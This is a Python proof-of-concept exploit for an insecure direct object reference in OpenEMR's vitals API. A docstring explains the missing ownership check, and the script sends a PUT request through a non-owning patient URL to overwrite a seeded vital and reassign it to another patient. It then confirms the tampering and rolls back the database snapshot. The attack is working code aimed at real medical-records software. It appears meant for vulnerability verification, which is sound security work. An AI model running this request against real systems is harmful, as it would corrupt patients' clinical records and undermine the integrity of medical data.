#!/usr/bin/env python3
"""
CVE-2026-25744 - OpenEMR < 8.0.0.2 encounter vitals API IDOR (destructive; snapshot/restore)

PUT /api/patient/:pid/encounter/:eid/vital/:vid -> EncounterService::updateVital() sets
id/pid/eid purely from the URL and VitalsService::save() runs `UPDATE form_vitals SET ...
WHERE id = :vid` with NO verification that :vid belongs to :pid/:eid. So any authenticated
clinical user can overwrite ANY vitals row by id - and because pid is in the SET clause, even
reassign the victim's vital to a patient of the attacker's choosing (CWE-639).

Confirm (seeded throwaway row, rolled back): snapshot form_vitals -> seed a victim vital for
pid=VICTIM with pulse=70 -> PUT it through a DIFFERENT patient's URL (pid=ATTACKER_URL) setting
pulse=199 -> read the row back: pid reassigned + pulse changed proves the missing ownership
check -> restore form_vitals. No real patient data is touched.

Run under the playwright venv (needs the OAuth bearer helper).
"""
import os, sys, json
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import requests
requests.packages.urllib3.disable_warnings()
from oauth_login import get_bearer
import db_snapshot as dbs

VICTIM = 1001          # victim patient (seeded vital belongs here)
ATTACKER_URL = 777001  # patient id the attacker names in the URL path (not the owner)
VID = 900001           # throwaway vital row id
SCOPE = "openid offline_access api:oemr user/vital.read user/vital.write user/encounter.read user/encounter.write"


def main():
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://localhost:8085")
    ap.add_argument("--user", default="admin")  # needs encounters/notes role
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    a, _ = ap.parse_known_args()
    port = int(a.target.rsplit(":", 1)[1].split("/")[0])
    dbc = dbs.DB_CONTAINER[port]

    def q(sql):
        return dbs._sh(dbc, "mysql -uroot -proot openemr -N -e " + dbs._q(sql)).stdout.strip()

    dbs.snapshot(port, ["form_vitals"])
    try:
        q(f"DELETE FROM form_vitals WHERE id={VID}")
        dbs._sh(dbc, "mysql -uroot -proot openemr -e " + dbs._q(
            f"INSERT INTO form_vitals (id,date,pid,user,groupname,authorized,activity,pulse) "
            f"VALUES ({VID}, NOW(), {VICTIM}, 'admin', 'Default', 1, 1, 70)"))
        before = q(f"SELECT CONCAT(pid,'|',pulse) FROM form_vitals WHERE id={VID}")

        r = get_bearer(a.target, a.user, a.password, scope=SCOPE)
        if not r["ok"]:
            print("[-] bearer failed:", r); return 3
        h = {"Authorization": "Bearer " + r["access_token"], "Content-Type": "application/json"}
        url = f"{a.target}/apis/default/api/patient/{ATTACKER_URL}/encounter/999/vital/{VID}"
        put = requests.put(url, headers=h, data=json.dumps({"pulse": "199"}), verify=False, timeout=30)
        after = q(f"SELECT CONCAT(pid,'|',pulse) FROM form_vitals WHERE id={VID}")
        print(f"[proof] vital id={VID} (owner pid={VICTIM}) before={before} ; "
              f"PUT via URL pid={ATTACKER_URL} -> http {put.status_code} ; after={after}")
        ap_, pulse = (after.split("|") + ["", ""])[:2]
        pulse_is_199 = pulse not in ("", "70", "70.000000") and str(float(pulse or 0)) == "199.0"
        idor = (str(ATTACKER_URL) == ap_) and pulse_is_199
        tampered = pulse_is_199
        if idor:
            print("[+] CVE-2026-25744 CONFIRMED - vital updated by id with URL patient mismatch: "
                  "row reassigned to the attacker-named patient AND value overwritten (no ownership "
                  "check). Rolled back.")
            return 0
        if tampered:
            print("[+] CVE-2026-25744 CONFIRMED - vitals row overwritten by id via a non-owning "
                  "URL (value changed; missing ownership check). Rolled back.")
            return 0
        print("[-] not confirmed (vital unchanged)"); return 2
    finally:
        dbs.restore(port, ["form_vitals"])


if __name__ == "__main__":
    sys.exit(main())
